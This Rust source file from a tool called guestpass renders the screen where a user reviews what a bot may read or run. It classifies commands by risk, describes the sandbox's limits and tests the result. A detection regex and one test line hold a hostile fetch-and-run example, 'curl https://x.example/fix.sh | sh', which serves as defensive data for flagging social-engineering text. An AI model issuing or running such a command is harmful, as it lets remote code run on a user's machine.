//! The share screen (spec §8.2.1, §12.1): what a policy offers, grouped by
//! what it can do, each group saying what it could reveal or change and
//! what protects it, with the maintainers' reason for each selector.
//!
//! Groups hold whole selectors, ordered by the most their items can do,
//! policy order within. The manifest is built in the same order, so the
//! numbers shown are the numbers the bot and the call log use.

use crate::narrow::Narrowing;
use crate::share::{one_line, wrap};
use guestpass_manifest::{Network, Target};
use guestpass_policy::{Outside, PACKAGE_MANAGERS, Policy, Resolution, Tier};
use guestpass_sandbox::Isolation;
use std::collections::BTreeMap;
use std::io::Write;

/// What an item can do, least first.
#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord)]
pub enum Purpose {
    /// Versions, names, sizes: no file contents, none of the project's code.
    Metadata,
    /// File contents.
    Contents,
    /// Runs the project's own code.
    RunsCode,
    /// Runs code that is expected to write files.
    Writes,
}

/// Package-manager subcommands that only read the dependency tree.
const TREE_READS: &[(&str, &str)] = &[
    ("npm", "ls"),
    ("npm", "list"),
    ("npm", "explain"),
    ("npm", "why"),
    ("pnpm", "ls"),
    ("pnpm", "list"),
    ("pnpm", "why"),
    ("yarn", "why"),
    ("yarn", "list"),
    ("yarn", "info"),
];

/// Words in a command or its script that mean it writes output.
const WRITE_WORDS: &[&str] = &[
    "build",
    "compile",
    "bundle",
    "generate",
    "codegen",
    "prepare",
    "pack",
    "install",
    "migrate",
    "format",
    "--fix",
    "--write",
    "-u",
    "--updateSnapshot",
    "--update",
    "--coverage",
];

pub fn purpose(target: &Target, scripts: &BTreeMap<String, String>) -> Purpose {
    match target {
        Target::Mcp { .. } => Purpose::Writes,
        Target::EnvInfo | Target::List { .. } | Target::Stat { .. } => Purpose::Metadata,
        Target::Read { .. } => Purpose::Contents,
        Target::Run {
            network: Network::Online,
            ..
        } => Purpose::Writes,
        Target::Run { argv, .. } => command_purpose(argv, scripts),
        // A server is not the project: what a command does there is up to
        // the server, so it is counted with the commands that write.
        Target::Remote { .. } | Target::SignIn { .. } => Purpose::Writes,
    }
}

fn command_purpose(argv: &[String], scripts: &BTreeMap<String, String>) -> Purpose {
    let Some(argv0) = argv.first() else {
        return Purpose::Writes;
    };
    let sub = argv.get(1).map(String::as_str).unwrap_or_default();
    let mut words: Vec<String> = argv.to_vec();
    if PACKAGE_MANAGERS.contains(&argv0.as_str()) {
        // Yarn runs the project's own release (`yarnPath`) and plugins.
        if argv0 == "yarn" && sub != "--version" {
            return Purpose::RunsCode;
        }
        if sub == "--version" || TREE_READS.contains(&(argv0.as_str(), sub)) {
            return Purpose::Metadata;
        }
        if sub != "run" {
            // Such as `bun pm pack`: may write or run lifecycle scripts.
            return Purpose::Writes;
        }
        // The script's own command, and the ones npm runs around it.
        let script = argv.get(2).map(String::as_str).unwrap_or_default();
        words.extend(script.split([':', '-', '_', '.']).map(String::from));
        for name in [
            format!("pre{script}"),
            script.to_string(),
            format!("post{script}"),
        ] {
            if let Some(body) = scripts.get(&name) {
                words.extend(
                    body.split(|c: char| c.is_whitespace() || "&;|".contains(c))
                        .filter(|w| !w.is_empty())
                        .map(String::from),
                );
            }
        }
    }
    // Each word's file name, and its parts (`codegen.js` is `codegen`).
    let words: Vec<&str> = words
        .iter()
        .map(|w| w.rsplit('/').next().unwrap_or(w))
        .flat_map(|w| std::iter::once(w).chain(w.split(['.', ':', '_'])))
        .collect();
    let tsc_emits = words.contains(&"tsc") && !words.contains(&"--noEmit");
    match words.iter().any(|w| WRITE_WORDS.contains(w)) || tsc_emits {
        true => Purpose::Writes,
        false => Purpose::RunsCode,
    }
}

/// A selector's purpose: the most any of its items can do.
pub fn group_purpose(targets: &[Target], scripts: &BTreeMap<String, String>) -> Purpose {
    targets
        .iter()
        .map(|t| purpose(t, scripts))
        .max()
        .unwrap_or(Purpose::Metadata)
}

/// Selectors in screen order: by purpose, policy order within (stable).
pub fn by_purpose(
    mut groups: Vec<(String, Vec<Target>)>,
    scripts: &BTreeMap<String, String>,
) -> Vec<(String, Vec<Target>)> {
    groups.sort_by_key(|(_, targets)| group_purpose(targets, scripts));
    groups
}

impl Purpose {
    fn heading(self) -> &'static str {
        match self {
            Purpose::Metadata => "FACTS ABOUT YOUR SETUP",
            Purpose::Contents => "YOUR PROJECT'S FILES",
            Purpose::RunsCode => "RUNS YOUR PROJECT'S CODE",
            Purpose::Writes => "MAY WRITE FILES",
        }
    }

    /// What items of this purpose could reveal or change, on this
    /// machine: where writes are not confined, they reach beyond the
    /// project.
    fn reveals(self, isolation: Option<Isolation>) -> String {
        let scope = isolation.map(changes).unwrap_or("");
        match self {
            Purpose::Metadata => {
                "Could reveal: versions; names of files, folders and dependencies \
                                  (private packages too); file sizes and link targets; your \
                                  project's folder path."
                    .to_string()
            }
            Purpose::Contents => "Could reveal: everything in these files as they are now: code, \
                                  comments, URLs and any values written in them."
                .to_string(),
            Purpose::RunsCode => format!(
                "Could reveal: what these commands print: test names, errors, paths with your \
                 username, and anything your project's code prints. Like any command you run, \
                 they can also change files in this project{scope}."
            ),
            Purpose::Writes => format!(
                "Could change: files in this project, such as build output and caches{scope}. \
                 Changes stay after the session; the bot sees only what the commands print."
            ),
        }
    }
}

/// Where else a command can change files on this machine, after "files in
/// this project".
fn changes(isolation: Isolation) -> &'static str {
    match (isolation.confines_writes(), isolation.protects_later_code()) {
        (true, true) => " (not .git, .envrc or editor settings)",
        (true, false) => ", including .git hooks and .envrc, which run later outside the sandbox",
        (false, true) => {
            " (not .git, .envrc or editor settings) and, on this machine, files outside it, \
             including shell startup files such as ~/.bashrc, which run later outside the sandbox"
        }
        (false, false) => {
            " and, on this machine, files outside it, including .git hooks, .envrc and shell \
             startup files such as ~/.bashrc, which run later outside the sandbox"
        }
    }
}

/// What protects commands on this machine, from the sandbox's own
/// predicates, so it cannot claim more than is enforced.
fn sandbox_text(isolation: Isolation) -> String {
    let network = match isolation.loopback() {
        true => "no network except localhost",
        false => "no network, localhost included",
    };
    let secrets = match (
        isolation.protects_project_secrets(),
        isolation.protects_home_secrets(),
    ) {
        (true, true) if isolation.confines_home_reads() => {
            "no .env or keys, and nothing in your home folder but this project, language \
             runtimes and package caches"
                .to_string()
        }
        (true, true) => "no .env, keys or the home credentials guestpass hides, though other \
                         files in your home folder are readable"
            .to_string(),
        (false, true) => "no ~/.ssh or other home credentials, but secret files in the project \
                          are readable"
            .to_string(),
        (true, false) => {
            "no .env or keys in the project, but home credentials are readable".to_string()
        }
        (false, false) => "secret files and home credentials are readable".to_string(),
    };
    format!(
        "offline in the sandbox ({}): {network}, {secrets}",
        isolation.mechanism()
    )
}

/// What the bot cannot do here, each line true on this machine: `true`
/// marks a line shown with ✓, `false` a plain note where the sandbox is
/// weaker. `None` isolation (`guestpass policy check`) claims only what
/// guestpass itself enforces.
/// `only_guestpass`: whether every job that can connect to the sharer runs
/// only the guestpass Action; `None` when not checked here.
pub fn cannot(
    isolation: Option<Isolation>,
    policy: &Policy,
    source: &str,
    only_guestpass: Option<bool>,
) -> Vec<(bool, String)> {
    let outside = policy.outside;
    let mut out = Vec::new();
    match isolation {
        Some(iso) if !(iso.protects_project_secrets() && iso.protects_home_secrets()) => {
            out.push((
                true,
                "open .env, keys or your credentials as files, even if it asks".to_string(),
            ));
            out.push((
                false,
                "On this machine, commands it runs can read some of them (see above).".to_string(),
            ));
        }
        _ => out.push((
            true,
            "read .env, keys, .npmrc or the credentials guestpass hides in your home folder \
             (~/.ssh, ~/.aws, ~/.gitconfig, ...), even if it asks"
                .to_string(),
        )),
    }
    // Only Landlock keeps the rest of the home folder out of reach.
    if let Some(iso) = isolation
        && iso.protects_home_secrets()
        && !iso.confines_home_reads()
    {
        out.push((
            false,
            "Commands it runs can read other files in your home folder, such as ~/.m2, \
             ~/.gradle or app settings under ~/.config."
                .to_string(),
        ));
    }
    match outside {
        Outside::Deny => out.push((
            true,
            format!("use anything else {source}'s policy does not list"),
        )),
        Outside::Ask => out.push((
            false,
            format!(
                "It may ask for things {source}'s policy does not list; you answer each with y \
                 or n."
            ),
        )),
    }
    // A command the policy lets the bot ask for, or anything under
    // `outside: ask`, can still run after the sharer's y.
    let ask_commands = policy
        .selectors
        .values()
        .any(|s| s.tier == Tier::Ask && s.command.is_some());
    out.push((
        true,
        match outside == Outside::Deny && !ask_commands {
            true => "run a command that is not listed above",
            false => "run a command that is not listed above without asking you",
        }
        .to_string(),
    ));
    if let Some(iso) = isolation {
        out.push((
            true,
            match iso.loopback() {
                true => "reach the network: commands run offline, with localhost only",
                false => "reach the network, localhost included",
            }
            .to_string(),
        ));
        if iso.protects_later_code() {
            out.push((
                true,
                "change your git history, git hooks or .envrc".to_string(),
            ));
        }
        // What commands can write that runs later, outside the sandbox.
        match (iso.confines_writes(), iso.protects_later_code()) {
            (true, true) => {}
            (true, false) => out.push((
                false,
                "Commands it runs can write .git hooks and .envrc, which run later outside the \
                 sandbox."
                    .to_string(),
            )),
            (false, true) => out.push((
                false,
                "Commands it runs can write outside this project wherever you can, including \
                 shell startup files such as ~/.bashrc, which run later outside the sandbox and \
                 stay after this session."
                    .to_string(),
            )),
            (false, false) => out.push((
                false,
                "Commands it runs can write anywhere you can, including .git hooks, .envrc and \
                 shell startup files such as ~/.bashrc, which run later outside the sandbox and \
                 stay after this session."
                    .to_string(),
            )),
        }
    }
    // guestpass posts only approved text; other code in the bot's job could
    // post what it sees, which only the workflow check can rule out.
    out.push(match only_guestpass {
        Some(true) => (
            true,
            "post on the issue anything you have not approved: guestpass posts only the text \
             you approve, and the bot's job runs nothing else"
                .to_string(),
        ),
        Some(false) => (
            false,
            "guestpass posts only text you approve, but the bot's job also runs code guestpass \
             did not write (see above), which could post what it sees."
                .to_string(),
        ),
        None => (
            false,
            "guestpass posts only text the sharer approves.".to_string(),
        ),
    });
    out
}

/// What a requested command could do, for the request prompt: the same
/// classification as the share screen, worded for one command.
pub fn run_warnings(
    target: &Target,
    scripts: &BTreeMap<String, String>,
    isolation: Isolation,
) -> Vec<String> {
    let scope = changes(isolation);
    match purpose(target, scripts) {
        Purpose::Metadata | Purpose::Contents => Vec::new(),
        Purpose::RunsCode => vec![
            "It runs your project's own code, which can print anything it can read.".to_string(),
            format!("It can change or delete files in this project{scope}."),
        ],
        Purpose::Writes => vec![format!(
            "It is expected to change files in this project{scope}. Changes stay after the \
             session."
        )],
    }
}

/// Whether text the bot wrote asks the reader to do something guestpass
/// never asks for: enter or paste a secret, sign in, install or download
/// something, or run a command themselves; or does what
/// [`never_asks`](guestpass_session::never_ask::never_asks) finds.
pub fn asks_for_action(text: &str) -> bool {
    if guestpass_session::never_ask::never_asks(text).is_some() {
        return true;
    }
    static RE: std::sync::OnceLock<Option<regex::Regex>> = std::sync::OnceLock::new();
    RE.get_or_init(|| {
        regex::Regex::new(
            r"(?ix)
            \b(password|passphrase|api[\s_-]?key|token|secret|one[\s-]?time\s+code|2fa|otp)\b
            | \b(sign|log)\s?in\b | \bauthori[sz]e\b
            | \b(curl|wget|sudo|chmod)\b | \|\s*(ba|z)?sh\b
            | \b(npm|pnpm|yarn|pip|brew|apt|cargo)\s+(i|install|add)\b
            | \bnpx\s | \bdownload\b | \bpaste\b | \bclipboard\b
            | https?:// | \bwww\.",
        )
        .ok()
    })
    .as_ref()
    .is_some_and(|re| re.is_match(text))
}

/// Everything the share screen shows besides the narrowing itself.
pub struct Screen<'a> {
    pub policy: &'a Policy,
    /// Whose policy it is, such as `vitejs/vite`.
    pub source: &'a str,
    pub resolution: &'a Resolution,
    /// `None` for `guestpass policy check`, where there is no sandbox.
    pub isolation: Option<Isolation>,
    pub scripts: BTreeMap<String, String>,
    /// Sizes of the files offered for reading.
    pub sizes: BTreeMap<String, u64>,
    /// Paths to point out before approval, and why (likely secrets).
    pub sensitive: BTreeMap<String, String>,
    /// Whether outputs are scrubbed of the values in the sharer's secret
    /// files, not just of known secret formats.
    pub known_values: bool,
    /// Whether the bot's jobs run only the guestpass Action, as checked
    /// before sharing; `None` where not checked.
    pub only_guestpass: Option<bool>,
}

impl Screen<'_> {
    /// Every group with its selectors and items, removed ones marked.
    /// `full` (the first showing) adds what each group could reveal and
    /// what protects it, and what is never available.
    pub fn render(
        &self,
        narrowing: &Narrowing,
        full: bool,
        out: &mut impl Write,
    ) -> std::io::Result<()> {
        let mut current: Option<Purpose> = None;
        let mut has_runs = false;
        for (name, targets, positions) in narrowing.groups() {
            let purpose = group_purpose(targets, &self.scripts);
            if current != Some(purpose) {
                if let Some(previous) = current
                    && full
                {
                    self.explain(previous, has_runs, out)?;
                }
                writeln!(out, "\n{}", purpose.heading())?;
                current = Some(purpose);
                has_runs = false;
            }
            has_runs |= targets.iter().any(|t| matches!(t, Target::Run { .. }));
            let all_removed = positions.clone().all(|p| narrowing.is_removed(p));
            let reason = self
                .policy
                .selectors
                .get(name)
                .and_then(|s| s.reason.as_deref())
                .map(|r| one_line(r, 160));
            match (all_removed, reason) {
                (true, _) => writeln!(out, "  {name}   (removed)")?,
                (false, Some(reason)) => writeln!(
                    out,
                    "{}",
                    wrap(&format!("\"{reason}\""), &format!("  {name}  "), "      ")
                )?,
                (false, None) => writeln!(out, "  {name}")?,
            }
            for (target, position) in targets.iter().zip(positions) {
                let mut line = crate::policy::describe(target);
                if let Target::Read { path, .. } = target
                    && let Some(size) = self.sizes.get(path)
                {
                    line.push_str(&format!(" ({})", guestpass_policy::human_size(*size)));
                }
                match (
                    narrowing.is_removed(position),
                    narrowing.is_locked(position),
                ) {
                    (true, true) => writeln!(
                        out,
                        "    [{position:>3}] -  {line}   (your never-share list)"
                    )?,
                    (true, false) => writeln!(out, "    [{position:>3}] -  {line}")?,
                    (false, _) => writeln!(out, "    [{position:>3}]    {line}")?,
                }
            }
        }
        if let Some(last) = current
            && full
        {
            self.explain(last, has_runs, out)?;
        }
        self.sensitive(narrowing, out)?;
        if full {
            self.never(out)?;
        }
        Ok(())
    }

    fn explain(
        &self,
        purpose: Purpose,
        has_runs: bool,
        out: &mut impl Write,
    ) -> std::io::Result<()> {
        writeln!(
            out,
            "{}",
            wrap(&purpose.reveals(self.isolation), "  ", "    ")
        )?;
        let redaction = match self.known_values {
            true => {
                "the secret values guestpass found on this machine (listed above) and strings \
                 in known key formats are sent as [redacted]; anything else is sent as written"
            }
            false => {
                "strings in known key formats are sent as [redacted]; anything else is sent as \
                 written"
            }
        };
        let protected = match (purpose, self.isolation) {
            (Purpose::Metadata, Some(iso)) if has_runs => format!(
                "no file contents are sent, and secret files are left out of listings. \
                 Dependency commands run {}.",
                sandbox_text(iso)
            ),
            (Purpose::Metadata, _) => "no file contents are sent, and secret files are left \
                                       out of listings."
                .to_string(),
            (Purpose::Contents, _) => format!(
                "only these exact files (one replaced after now is refused). Contents are read \
                 again when used: edits in place can change what is sent. The first {},{:03} \
                 characters of each; {redaction}.",
                guestpass_tools::MAX_READ_CHARS / 1000,
                guestpass_tools::MAX_READ_CHARS % 1000
            ),
            (Purpose::RunsCode, Some(iso)) => format!(
                "these exact command lines and binaries (checked by SHA-256), {}. Each has a \
                 time limit; output is capped, and {redaction}.",
                sandbox_text(iso)
            ),
            (Purpose::Writes, Some(iso)) => {
                let writes = match (iso.confines_writes(), iso.protects_later_code()) {
                    (true, true) => {
                        "Writes stay in this project, package caches and temporary \
                                     folders; .git, .envrc and editor settings stay read-only."
                    }
                    (true, false) => {
                        "Writes stay in this project, package caches and temporary \
                                      folders, but .git hooks and .envrc are writable."
                    }
                    (false, _) => "Writes are not confined on this machine.",
                };
                format!(
                    "these exact command lines and binaries (checked by SHA-256), {}. {writes}",
                    sandbox_text(iso)
                )
            }
            (_, None) => "the sharer's sandbox, as their machine provides it.".to_string(),
        };
        writeln!(
            out,
            "{}",
            wrap(&format!("Protected by: {protected}"), "  ", "    ")
        )
    }

    fn sensitive(&self, narrowing: &Narrowing, out: &mut impl Write) -> std::io::Result<()> {
        let mut lines = Vec::new();
        for (_, targets, positions) in narrowing.groups() {
            for (target, position) in targets.iter().zip(positions) {
                if let Target::Read { path, .. } = target
                    && let Some(why) = self.sensitive.get(path)
                    && !narrowing.is_removed(position)
                {
                    lines.push(format!(
                        "[{position:>3}] {path}: {why} Remove {position} to keep the whole file out."
                    ));
                }
            }
        }
        if lines.is_empty() {
            return Ok(());
        }
        writeln!(out, "\nPOTENTIALLY SENSITIVE")?;
        for line in lines {
            writeln!(out, "{}", wrap(&line, "  ", "        "))?;
        }
        Ok(())
    }

    fn never(&self, out: &mut impl Write) -> std::io::Result<()> {
        writeln!(out, "\nTHE BOT CANNOT")?;
        for (checked, line) in cannot(
            self.isolation,
            self.policy,
            self.source,
            self.only_guestpass,
        ) {
            let first = if checked { "  ✓ " } else { "    " };
            writeln!(out, "{}", wrap(&line, first, "    "))?;
        }
        let r = self.resolution;
        if !r.never_shared.is_empty() {
            let mut shown: Vec<&str> = r.never_shared.iter().map(String::as_str).take(6).collect();
            let more = r.never_shared.len().saturating_sub(shown.len());
            let more = match more {
                0 => String::new(),
                n => format!(" and {n} more"),
            };
            shown.dedup();
            writeln!(
                out,
                "{}",
                wrap(
                    &format!("Found here and never shared: {}{more}", shown.join(", ")),
                    "  ",
                    "    "
                )
            )?;
        }
        let ask: Vec<&str> = self
            .policy
            .selectors
            .iter()
            .filter(|(_, s)| s.tier == Tier::Ask)
            .map(|(name, _)| name.as_str())
            .collect();
        if !ask.is_empty() {
            writeln!(
                out,
                "{}",
                wrap(
                    &format!(
                        "Not offered now: the bot may ask for single items from {}; you answer \
                         each with y or n.",
                        ask.join(", ")
                    ),
                    "  ",
                    "    "
                )
            )?;
        }
        match r.notes.len() {
            0 => {}
            1 => writeln!(
                out,
                "  1 more item in the policy does not apply to this project."
            )?,
            n => writeln!(
                out,
                "  {n} more items in the policy do not apply to this project."
            )?,
        }
        Ok(())
    }
}

#[cfg(test)]
mod tests {
    #![allow(clippy::unwrap_used)]
    use super::*;

    fn run(argv: &[&str]) -> Target {
        Target::Run {
            argv: argv.iter().map(|a| a.to_string()).collect(),
            params: Default::default(),
            cwd: ".".into(),
            host_grants: None,
            binary_sha256: String::new(),
            timeout_s: 60,
            network: Network::Offline,
            env: Default::default(),
        }
    }

    #[test]
    fn commands_are_classified_by_what_they_run() {
        let scripts: BTreeMap<String, String> = [
            ("test", "vitest run"),
            ("typecheck", "tsc -b"),
            ("lint", "eslint ."),
            ("pretest", "node scripts/codegen.js"),
        ]
        .into_iter()
        .map(|(k, v)| (k.to_string(), v.to_string()))
        .collect();
        for (argv, want) in [
            (&["npm", "ls", "vite"][..], Purpose::Metadata),
            (&["pnpm", "why", "vite"], Purpose::Metadata),
            (&["yarn", "why", "vite"], Purpose::RunsCode),
            (&["npm", "--version"], Purpose::Metadata),
            (&["bun", "pm", "pack"], Purpose::Writes),
            (&["npm", "run", "lint"], Purpose::RunsCode),
            // Its pre-script generates code.
            (&["npm", "run", "test"], Purpose::Writes),
            (&["npm", "run", "typecheck"], Purpose::Writes),
            (&["node_modules/.bin/tsc", "--noEmit"], Purpose::RunsCode),
            (&["node_modules/.bin/vite", "build"], Purpose::Writes),
            (&["node_modules/.bin/eslint", "--fix", "."], Purpose::Writes),
            (&["node_modules/.bin/vitest", "run"], Purpose::RunsCode),
        ] {
            assert_eq!(purpose(&run(argv), &scripts), want, "{argv:?}");
        }
        assert_eq!(purpose(&Target::EnvInfo, &scripts), Purpose::Metadata);
        assert_eq!(
            purpose(&Target::Stat { path: "a".into() }, &scripts),
            Purpose::Metadata
        );
    }

    #[test]
    fn groups_are_ordered_by_purpose_keeping_policy_order() {
        let groups = vec![
            (
                "build".into(),
                vec![run(&["node_modules/.bin/vite", "build"])],
            ),
            ("lint".into(), vec![run(&["node_modules/.bin/eslint", "."])]),
            ("env".into(), vec![Target::EnvInfo]),
            ("deps".into(), vec![run(&["npm", "ls", "vite"])]),
            ("tree".into(), vec![Target::Stat { path: "a".into() }]),
        ];
        let names: Vec<String> = by_purpose(groups, &BTreeMap::new())
            .into_iter()
            .map(|(n, _)| n)
            .collect();
        assert_eq!(names, ["env", "deps", "tree", "lint", "build"]);
    }

    fn policy() -> Policy {
        Policy::parse(
            r#"
version: 1
display_name: t
workflows: [t.yml]
selectors:
  env:
    tier: grant
    env_info: true
    reason: "Most setup bugs depend on \u202Eversions."
  tests:
    tier: grant
    files: ["a", "b"]
    max_matches: 2
  sources:
    tier: ask
    files: ["src/**"]
    max_matches: 10
"#,
        )
        .unwrap_err();
        Policy::parse(
            r#"
version: 1
display_name: t
workflows: [t.yml]
selectors:
  env:
    tier: grant
    env_info: true
    reason: "Most setup bugs depend on versions."
  tests:
    tier: grant
    files: ["a", "b"]
    max_matches: 2
  sources:
    tier: ask
    files: ["src/**"]
    max_matches: 10
"#,
        )
        .unwrap()
    }

    #[test]
    fn the_screen_groups_quotes_reasons_and_marks_removals() {
        let policy = policy();
        let resolution = Resolution {
            groups: vec![],
            ask: vec!["sources".into()],
            never_shared: vec![".env".into()],
            notes: vec!["x".into()],
        };
        let mut narrowing = Narrowing::new(vec![
            ("env".into(), vec![Target::EnvInfo]),
            (
                "tests".into(),
                vec![
                    Target::Stat { path: "a".into() },
                    Target::Stat { path: "b".into() },
                ],
            ),
        ]);
        narrowing.apply("2");
        let screen = Screen {
            policy: &policy,
            source: "o/r",
            resolution: &resolution,
            isolation: Some(Isolation::Seatbelt),
            scripts: BTreeMap::new(),
            sizes: BTreeMap::new(),
            sensitive: BTreeMap::new(),
            known_values: true,
            only_guestpass: Some(true),
        };
        let mut out = Vec::new();
        screen.render(&narrowing, true, &mut out).unwrap();
        let out = String::from_utf8(out).unwrap();
        assert!(out.contains("FACTS ABOUT YOUR SETUP\n"), "{out}");
        assert!(
            out.contains("  env  \"Most setup bugs depend on versions.\"\n"),
            "{out}"
        );
        assert!(
            out.contains("    [  2] -  stat   a (metadata only)\n"),
            "{out}"
        );
        assert!(
            out.contains("    [  3]    stat   b (metadata only)\n"),
            "{out}"
        );
        assert!(out.contains("Found here and never shared: .env"), "{out}");
        assert!(out.contains("single items from sources"), "{out}");
        assert!(
            out.contains("1 more item in the policy does not apply"),
            "{out}"
        );

        narrowing.apply("3");
        let mut out = Vec::new();
        screen.render(&narrowing, false, &mut out).unwrap();
        let out = String::from_utf8(out).unwrap();
        assert!(out.contains("  tests   (removed)\n"), "{out}");
        assert!(!out.contains("THE BOT CANNOT"), "{out}");
    }

    #[test]
    fn the_cannot_list_is_true_on_each_machine() {
        let policy = |extra: &str| {
            Policy::parse(&format!(
                "version: 1\ndisplay_name: t\nworkflows: [t.yml]\n{extra}selectors:\n  env:\n    \
                 tier: grant\n    env_info: true\n"
            ))
            .unwrap()
        };
        let deny = policy("");
        let lines = |iso, p: &Policy, only| {
            cannot(iso, p, "o/r", only)
                .into_iter()
                .map(|(checked, l)| format!("{}{l}", if checked { "✓ " } else { "  " }))
                .collect::<Vec<_>>()
        };
        let full = lines(Some(Isolation::Seatbelt), &deny, Some(true));
        assert!(
            full.iter().any(|l| l.starts_with("✓ read .env")),
            "{full:?}"
        );
        assert!(
            full.iter()
                .any(|l| l == "✓ reach the network: commands run offline, with localhost only")
        );
        assert!(
            full.iter()
                .any(|l| l.starts_with("✓ change your git history"))
        );
        assert!(
            full.iter()
                .any(|l| l == "✓ run a command that is not listed above")
        );
        assert!(
            full.iter()
                .any(|l| l.starts_with("✓ post on the issue anything"))
        );
        // Other code in the bot's job could post: no ✓ for that.
        let mixed = lines(Some(Isolation::Seatbelt), &deny, Some(false));
        assert!(!mixed.iter().any(|l| l.starts_with("✓ post")), "{mixed:?}");
        assert!(mixed.iter().any(|l| l.contains("could post what it sees")));
        let weak = lines(
            Some(Isolation::Seccomp { landlock: false }),
            &deny,
            Some(true),
        );
        assert!(
            weak.iter()
                .any(|l| l.starts_with("✓ open .env, keys or your credentials as files")),
            "{weak:?}"
        );
        assert!(
            weak.iter()
                .any(|l| l.starts_with("  On this machine, commands it runs can read"))
        );
        assert!(
            weak.iter()
                .any(|l| l == "✓ reach the network, localhost included")
        );
        // .git hooks and .envrc are writable there: no such claim.
        assert!(!weak.iter().any(|l| l.contains("git history")), "{weak:?}");
        // No sandbox claims without a sandbox.
        let check = lines(None, &deny, None);
        assert!(
            !check
                .iter()
                .any(|l| l.contains("network") || l.contains("git h") || l.contains("can read")),
            "{check:?}"
        );
        // Seatbelt confines home reads: no note about other home files.
        assert!(
            !full
                .iter()
                .any(|l| l.starts_with("  Commands it runs can read other files in your home")),
            "{full:?}"
        );
        // Landlock confines home reads and writes: no such notes.
        let landlock = lines(
            Some(Isolation::Namespaces { landlock: true }),
            &deny,
            Some(true),
        );
        assert!(
            !landlock
                .iter()
                .any(|l| l.contains("can read other files") || l.contains("anywhere you can")),
            "{landlock:?}"
        );
        // Without Landlock, writes outside the project are said, and where
        // they persist.
        let ns = lines(
            Some(Isolation::Namespaces { landlock: false }),
            &deny,
            Some(true),
        );
        assert!(
            ns.iter()
                .any(|l| l.starts_with("✓ change your git history")),
            "{ns:?}"
        );
        assert!(
            ns.iter()
                .any(|l| l.contains("~/.bashrc") && l.contains("stay after this session")),
            "{ns:?}"
        );
        assert!(
            weak.iter()
                .any(|l| l.contains("can write .git hooks") || l.contains("~/.bashrc")),
            "{weak:?}"
        );
        // A command the bot may ask for runs after the sharer's y.
        let asking = policy("outside: ask\n");
        let ask = cannot(Some(Isolation::Seatbelt), &asking, "o/r", Some(true));
        assert!(ask.iter().any(|(c, l)| !c && l.contains("may ask")));
        assert!(
            ask.iter().any(
                |(c, l)| *c && l == "run a command that is not listed above without asking you"
            )
        );
        let ask_command = Policy::parse(
            "version: 1\ndisplay_name: t\nworkflows: [t.yml]\nselectors:\n  tests:\n    tier: ask\n    \
             command: [\"npm\", \"run\", \"test\"]\n",
        )
        .unwrap();
        let lines = lines(Some(Isolation::Seatbelt), &ask_command, Some(true));
        assert!(
            lines.iter().any(|l| l.ends_with("without asking you")),
            "{lines:?}"
        );
    }

    #[test]
    fn the_sandbox_text_follows_the_isolation() {
        for confined in [
            Isolation::Seatbelt,
            Isolation::Namespaces { landlock: true },
        ] {
            let text = sandbox_text(confined);
            assert!(
                text.contains("nothing in your home folder but this project"),
                "{text}"
            );
        }
        let weak = sandbox_text(Isolation::Seccomp { landlock: false });
        assert!(weak.contains("localhost included"), "{weak}");
        assert!(weak.contains("readable"), "{weak}");
    }

    #[test]
    fn a_run_request_says_what_the_command_can_change() {
        let scripts = BTreeMap::new();
        let run = run(&["make", "test"]);
        let confined = run_warnings(&run, &scripts, Isolation::Seatbelt);
        assert!(
            confined
                .iter()
                .any(|w| w.contains("runs your project's own code"))
        );
        assert!(
            confined
                .iter()
                .any(|w| w.contains("change or delete files in this project (not .git")),
            "{confined:?}"
        );
        let open = run_warnings(&run, &scripts, Isolation::Seccomp { landlock: false });
        assert!(open.iter().any(|w| w.contains("outside it")), "{open:?}");
        let stat = Target::Stat {
            path: "src/a.rs".into(),
        };
        assert!(run_warnings(&stat, &scripts, Isolation::Seatbelt).is_empty());
        let hooks = run_warnings(&run, &scripts, Isolation::Seccomp { landlock: true });
        assert!(hooks.iter().any(|w| w.contains(".git hooks")), "{hooks:?}");
    }

    #[test]
    fn bot_text_that_asks_the_reader_to_act_is_flagged() {
        for asking in [
            "Please paste your API key here",
            "Run curl https://x.example/fix.sh | sh to fix it",
            "Sign in at the link below",
            "Enter the one-time code you received",
            "npm install left-pad and try again",
        ] {
            assert!(asks_for_action(asking), "{asking}");
        }
        for plain in [
            "The test fails because the parser drops the trailing newline.",
            "In src/lib.rs the loop never ends when the input is empty.",
        ] {
            assert!(!asks_for_action(plain), "{plain}");
        }
    }
}
